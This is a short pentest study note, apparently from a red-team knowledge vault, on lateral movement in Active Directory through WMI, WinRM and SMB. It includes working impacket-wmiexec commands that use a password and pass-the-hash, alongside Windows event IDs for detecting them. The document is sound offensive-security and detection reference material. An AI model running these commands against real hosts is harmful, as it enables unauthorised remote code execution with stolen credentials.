---
note_id: AD-5-01
title: "WMI / WinRM / SMB remote execution"
type: technique
phase: lateral
mitre: [T1047, T1021.002, T1021.006]
impact_tier: standard
state_modifying: false
tools: [impacket, netexec, evilwinrm]
canvas_node_id: 5bc0ee7968b2
tags: [active-directory, technique, phase/lateral, mitre/T1047, mitre/T1021.002, mitre/T1021.006]
aliases: ["WMI / WinRM / SMB remote execution"]
---

# WMI / WinRM / SMB remote execution

**MITRE:** `T1047 / T1021.002 / T1021.006`  |  **Phase:** `lateral`  |  **Tools:** `impacket`, `netexec`, `evilwinrm`
> **Detection:** WMI-Activity operational log; 4688; 7045 service creation.

---

### Affected object / attribute
**WMI `Win32_Process::Create`** on the target.

### Concept (deep)
WMI executes commands remotely; `wmiexec.py` runs semi-interactively, no service binary dropped.

### Commands
```bash
# ── wmiexec with password ───────────────────────────────────────────
impacket-wmiexec corp.local/admin:'Password123!'@10.10.10.6

# ── wmiexec with hash ───────────────────────────────────────────────
impacket-wmiexec -hashes :<nt> corp.local/admin@10.10.10.6
```

### Detection
**4688** with parent `WmiPrvSE.exe`; WMI activity (**5857/5860/5861**); **Sysmon 1/11**.

---

## Connections
- **Parent MOC:** [[05 - Lateral Movement]]
- **Upstream / Prerequisites:** [[Pass-the-hash]] *(NTLM hash)*, [[Overpass-the-hash]] *(AES -> TGT)*
- **Downstream / Next Steps:** [[M5 - Multi-Host - DC Access]] *(remote shell)*
- **Tools Used:** [[impacket]], [[NetExec]], [[evil-winrm]]
- **Visual Map:** [[AD.canvas]]
